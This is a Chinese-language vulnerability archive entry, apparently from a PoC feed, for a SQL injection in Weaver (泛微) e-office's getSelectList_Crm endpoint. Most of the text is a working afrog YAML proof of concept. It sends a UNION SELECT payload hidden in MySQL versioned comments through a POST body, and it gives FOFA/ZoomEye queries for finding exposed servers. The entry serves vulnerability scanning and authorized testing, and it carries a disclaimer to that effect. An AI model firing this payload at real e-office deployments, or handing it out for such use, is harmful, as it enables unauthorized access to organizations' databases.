---
title: 'ecology-e-office-getselectlist-crm-sqli: 泛微e-office系统存在SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微e_office
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ecology-e-office-getselectlist-crm-sqli.yaml
biupoc_url: https://poc.biu.life/ti/BW25YtaUN7EeQiBXnHVW_TIkt8ylwcjyMX59Bxe-liz5vobxIaexSsu_RBArRxFyFjG8ASSZfmifvhcpo1opcYbdUiZYzlo6fdwDyney4ZGHW51TnWukrOKDAp-V4we3XbN2LHUVPg
references:
- https://github.com/fliggyaa/fscanpoc
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://github.com/SleepingBag945/dddd/releases
---

# ecology-e-office-getselectlist-crm-sqli: 泛微e-office系统存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BW25YtaUN7EeQiBXnHVW_TIkt8ylwcjyMX59Bxe-liz5vobxIaexSsu_RBArRxFyFjG8ASSZfmifvhcpo1opcYbdUiZYzlo6fdwDyney4ZGHW51TnWukrOKDAp-V4we3XbN2LHUVPg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微e_office
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

FOFA: app="泛微-EOffice"ZoomEye: app:"泛微移动办公平台e-mobile"

## PoC

```yaml
id: ecology-e-office-getselectlist-crm-sqli

info:
  name: 泛微e-office系统存在SQL注入漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    FOFA: app="泛微-EOffice"
    ZoomEye: app:"泛微移动办公平台e-mobile"
  tags: ecology,sqli,e-mobile,e-office,e-cology
  created: 2023/10/25

set:
  randInt: randomInt(60000, 66800)
  # randMd5: md5(string(randomInt))
rules:
  r0:
    request:
      method: POST
      path: /E-mobile/App/Init.php?m=getSelectList_Crm
      body: |
        cc_parent_id=-999 /*!50000union*/ /*!50000select*/ 1,md5({{randInt}})#
    expression: response.status == 200 && response.body.bcontains(bytes(md5(string(randInt))))
expression: r0()
```

独立文件：[`pocs/2025/2025_ecology-e-office-getselectlist-crm-sqli-泛微e-office系统存在sql注入漏洞.yaml`](../../pocs/2025/2025_ecology-e-office-getselectlist-crm-sqli-泛微e-office系统存在sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ecology-e-office-getselectlist-crm-sqli.yaml
- https://github.com/fliggyaa/fscanpoc
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://github.com/SleepingBag945/dddd/releases
